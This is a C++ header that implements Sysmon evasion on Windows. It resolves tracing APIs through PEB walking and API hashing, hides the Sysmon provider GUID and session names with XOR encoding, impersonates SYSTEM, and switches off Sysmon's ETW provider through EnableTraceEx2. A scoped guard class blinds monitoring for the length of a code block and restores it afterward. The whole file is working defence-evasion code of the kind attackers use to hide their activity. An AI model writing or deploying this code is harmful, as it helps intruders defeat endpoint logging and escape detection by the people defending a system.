#pragma once

#include "token.h"

#include <Windows.h>
#include <evntrace.h>
#include <atomic>
#include <mutex>
#include <cstdint>
#include <intrin.h>

#pragma comment(lib, "Advapi32.lib")

namespace etw {

namespace impl {

constexpr uint32_t hash32(const char* s) {
    uint32_t h = 0x811C9DC5u;
    while (*s) {
        h = (h ^ static_cast<uint8_t>(*s)) * 0x01000193u;
        ++s;
    }
    return h;
}

inline HMODULE module_by_hash(uint32_t hash) {
#ifdef _WIN64
    auto peb = reinterpret_cast<uint8_t*>(__readgsqword(0x60));
    auto ldr = *reinterpret_cast<uint8_t**>(peb + 0x18);
    auto head_link = ldr + 0x20;
#else
    auto peb = reinterpret_cast<uint8_t*>(__readfsdword(0x30));
    auto ldr = *reinterpret_cast<uint8_t**>(peb + 0x0C);
    auto head_link = ldr + 0x10;
#endif

    auto cur_link = *reinterpret_cast<uint8_t**>(head_link);
    while (cur_link && cur_link != head_link) {
#ifdef _WIN64
        auto base = *reinterpret_cast<HMODULE*>(cur_link + 0x30);
        auto name_len = *reinterpret_cast<USHORT*>(cur_link + 0x58);
        auto name_buf = *reinterpret_cast<wchar_t**>(cur_link + 0x60);
#else
        auto base = *reinterpret_cast<HMODULE*>(cur_link + 0x18);
        auto name_len = *reinterpret_cast<USHORT*>(cur_link + 0x2C);
        auto name_buf = *reinterpret_cast<wchar_t**>(cur_link + 0x30);
#endif
        uint32_t h = 0x811C9DC5u;
        size_t chars = name_len / sizeof(wchar_t);
        for (size_t i = 0; i < chars; ++i) {
            wchar_t c = name_buf[i];
            if (c >= L'A' && c <= L'Z')
                c += 32;
            h = (h ^ static_cast<uint8_t>(c)) * 0x01000193u;
        }
        if (h == hash)
            return base;
        cur_link = *reinterpret_cast<uint8_t**>(cur_link);
    }
    return nullptr;
}

inline FARPROC export_by_hash(HMODULE m, uint32_t hash) {
    if (!m)
        return nullptr;
    auto base = reinterpret_cast<uint8_t*>(m);
    auto dos = reinterpret_cast<PIMAGE_DOS_HEADER>(base);
    if (dos->e_magic != 0x5A4D)
        return nullptr;
    auto nt = reinterpret_cast<PIMAGE_NT_HEADERS>(base + dos->e_lfanew);
    if (nt->Signature != 0x00004550)
        return nullptr;
    auto& dir = nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT];
    if (!dir.VirtualAddress || !dir.Size)
        return nullptr;
    auto exp = reinterpret_cast<PIMAGE_EXPORT_DIRECTORY>(base + dir.VirtualAddress);
    auto names = reinterpret_cast<DWORD*>(base + exp->AddressOfNames);
    auto ords = reinterpret_cast<WORD*>(base + exp->AddressOfNameOrdinals);
    auto funcs = reinterpret_cast<DWORD*>(base + exp->AddressOfFunctions);
    for (DWORD i = 0; i < exp->NumberOfNames; ++i) {
        auto n = reinterpret_cast<const char*>(base + names[i]);
        if (hash32(n) == hash)
            return reinterpret_cast<FARPROC>(base + funcs[ords[i]]);
    }
    return nullptr;
}

constexpr uint16_t k_xor = 0xA5A5;

template <size_t N>
struct enc_w {
    wchar_t buf[N];

    constexpr enc_w(const wchar_t (&s)[N]) : buf{} {
        for (size_t i = 0; i < N; ++i)
            buf[i] = static_cast<wchar_t>(s[i] ^ k_xor);
    }

    void decode(wchar_t* out) const {
        for (size_t i = 0; i < N; ++i)
            out[i] = static_cast<wchar_t>(buf[i] ^ k_xor);
    }

    static constexpr size_t size() { return N; }
};

struct prop_buffer {
    EVENT_TRACE_PROPERTIES base;
    wchar_t logger_name[256];
    wchar_t log_file_name[256];
};

inline void init_props(prop_buffer& buf) {
    ZeroMemory(&buf, sizeof(buf));
    buf.base.Wnode.BufferSize = sizeof(buf);
    buf.base.LoggerNameOffset = FIELD_OFFSET(prop_buffer, logger_name);
    buf.base.LogFileNameOffset = FIELD_OFFSET(prop_buffer, log_file_name);
}

using control_trace_w_t = ULONG(WINAPI*)(TRACEHANDLE, LPCWSTR,
                                           PEVENT_TRACE_PROPERTIES, ULONG);
using enable_trace_ex2_t = ULONG(WINAPI*)(TRACEHANDLE, LPCGUID, ULONG, UCHAR,
                                          ULONGLONG, ULONGLONG, ULONG,
                                          PENABLE_TRACE_PARAMETERS);

inline control_trace_w_t g_ctrl = nullptr;
inline enable_trace_ex2_t g_enable = nullptr;

inline bool resolve_apis() {
    if (g_ctrl && g_enable)
        return true;

    constexpr uint32_t h_advapi32 = hash32("advapi32.dll");
    constexpr uint32_t h_control_trace_w = hash32("ControlTraceW");
    constexpr uint32_t h_enable_trace_ex2 = hash32("EnableTraceEx2");

    HMODULE advapi = module_by_hash(h_advapi32);
    if (!advapi) {
        wchar_t name[16] = {L'a', L'd', L'v', L'a', L'p', L'i', L'3', L'2',
                            L'.', L'd', L'l', L'l', 0, 0, 0, 0};
        advapi = LoadLibraryW(name);
    }
    if (!advapi)
        return false;

    g_ctrl = reinterpret_cast<control_trace_w_t>(
        export_by_hash(advapi, h_control_trace_w));
    g_enable = reinterpret_cast<enable_trace_ex2_t>(
        export_by_hash(advapi, h_enable_trace_ex2));
    return g_ctrl && g_enable;
}

inline GUID get_sysmon_guid() {
    static const uint8_t enc[16] = {
        0x5F ^ 0x5A, 0x38 ^ 0x5A, 0x70 ^ 0x5A, 0x57 ^ 0x5A,
        0x2A ^ 0x5A, 0xC2 ^ 0x5A,
        0xE0 ^ 0x5A, 0x43 ^ 0x5A,
        0xBF ^ 0x5A, 0x4C ^ 0x5A,
        0x06 ^ 0x5A, 0xF5 ^ 0x5A, 0x69 ^ 0x5A, 0x8F ^ 0x5A, 0xFB ^ 0x5A, 0xD9 ^ 0x5A};
    GUID g{};
    auto* out = reinterpret_cast<uint8_t*>(&g);
    for (int i = 0; i < 16; ++i)
        out[i] = enc[i] ^ 0x5A;
    return g;
}

constexpr enc_w k_s1 = L"EventLog-Microsoft-Windows-Sysmon%4Operational";
constexpr enc_w k_s2 = L"Eventlog-Microsoft-Windows-Sysmon%4Operational";
constexpr enc_w k_s3 = L"EventLog-Microsoft-Windows-Sysmon/Operational";
constexpr enc_w k_s4 = L"EventLog-Microsoft-Windows-Sysmon-Operational";

inline bool query_handle(TRACEHANDLE& out_handle) {
    if (!resolve_apis())
        return false;

    wchar_t name1[k_s1.size()];
    k_s1.decode(name1);
    wchar_t name2[k_s2.size()];
    k_s2.decode(name2);
    wchar_t name3[k_s3.size()];
    k_s3.decode(name3);
    wchar_t name4[k_s4.size()];
    k_s4.decode(name4);
    const wchar_t* names[] = {name1, name2, name3, name4, nullptr};

    for (int i = 0; names[i]; ++i) {
        prop_buffer buf;
        init_props(buf);
        ULONG r = g_ctrl(0, names[i], &buf.base, EVENT_TRACE_CONTROL_QUERY);
        if (r == ERROR_SUCCESS) {
            out_handle = buf.base.Wnode.HistoricalContext;
            return true;
        }
    }
    return false;
}

}

inline std::atomic<bool> g_disabled{false};
inline std::atomic<int> g_silence_ref{0};
inline std::atomic<bool> g_impersonated{false};
inline std::mutex g_silence_mutex;

inline bool Initialize() {
    static std::once_flag once;
    static bool ok = false;
    std::call_once(once, []() {
        ok = token::BecomeSystem();
        g_impersonated.store(ok, std::memory_order_release);
    });
    return ok;
}

inline bool Disable() {
    if (g_disabled.load())
        return true;
    if (!impl::resolve_apis())
        return true;

    TRACEHANDLE h = 0;
    if (!impl::query_handle(h))
        return true;

    Initialize();

    GUID guid = impl::get_sysmon_guid();
    ULONG r = impl::g_enable(h, &guid, EVENT_CONTROL_CODE_DISABLE_PROVIDER,
                             0, 0, 0, 0, nullptr);
    if (r == ERROR_SUCCESS)
        g_disabled.store(true);
    return true;
}

inline bool Enable() {
    if (!g_disabled.load())
        return true;
    if (!impl::resolve_apis())
        return true;

    TRACEHANDLE h = 0;
    if (!impl::query_handle(h))
        return true;

    GUID guid = impl::get_sysmon_guid();
    constexpr UCHAR k_level = 5;
    constexpr ULONGLONG k_all_keywords = 0xFFFFFFFFFFFFFFFFULL;

    ULONG r = impl::g_enable(h, &guid, EVENT_CONTROL_CODE_ENABLE_PROVIDER,
                             k_level, k_all_keywords, 0, 0, nullptr);
    if (r == ERROR_SUCCESS)
        g_disabled.store(false);
    return true;
}

inline void Cleanup() {
    if (g_disabled.load())
        Enable();
    if (g_impersonated.exchange(false, std::memory_order_acq_rel)) {
        token::RevertSelf();
    }
}

class Scope {
    bool active_ = false;

public:
    Scope() {
        std::lock_guard<std::mutex> lk(g_silence_mutex);
        if (g_silence_ref.fetch_add(1) == 0) {
            active_ = Disable();
            if (!active_) {
                g_silence_ref.fetch_sub(1);
                return;
            }
        } else {
            active_ = true;
        }
    }

    ~Scope() {
        if (!active_)
            return;
        std::lock_guard<std::mutex> lk(g_silence_mutex);
        if (g_silence_ref.fetch_sub(1) == 1)
            Enable();
    }

    Scope(const Scope&) = delete;
    Scope& operator=(const Scope&) = delete;
    Scope(Scope&&) = delete;
    Scope& operator=(Scope&&) = delete;

    bool active() const { return active_; }
};

}
